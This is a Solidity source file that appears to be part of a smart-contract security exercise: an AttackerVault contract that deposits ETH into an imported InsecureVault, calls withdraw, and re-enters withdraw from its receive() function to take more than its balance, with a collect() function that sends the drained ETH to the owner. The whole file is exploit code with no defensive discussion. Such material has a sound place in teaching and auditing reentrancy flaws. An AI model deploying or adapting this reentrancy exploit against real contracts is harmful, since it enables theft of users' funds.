// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;
import "./InsecureVault.sol";

contract AttackerVault {
    InsecureVault public target;
    address public owner;
    uint256 public reentryAmount = 0.1 ether;
    bool public inAttack;

    constructor(InsecureVault _target) {
    target = _target;
    owner = msg.sender;
}


    // start attack: deposit some ETH and trigger withdraw
    function startAttack() external payable {
        require(msg.sender == owner, "only owner");
        require(msg.value >= reentryAmount, "need funds");
        // deposit to get a balance in target
        target.deposit{value: msg.value}();
        // call withdraw on target to receive funds, triggering receive() reentry
        target.withdraw(reentryAmount);
    }

    receive() external payable {
        if (inAttack) return;
        inAttack = true;
        // try to reenter while target still has balance
        uint256 tv = address(target).balance;
        if (tv >= reentryAmount) {
            // reenter withdraw repeatedly
            target.withdraw(reentryAmount);
        }
        inAttack = false;
    }

    function collect() external {
        require(msg.sender == owner);
        payable(owner).transfer(address(this).balance);
    }
}
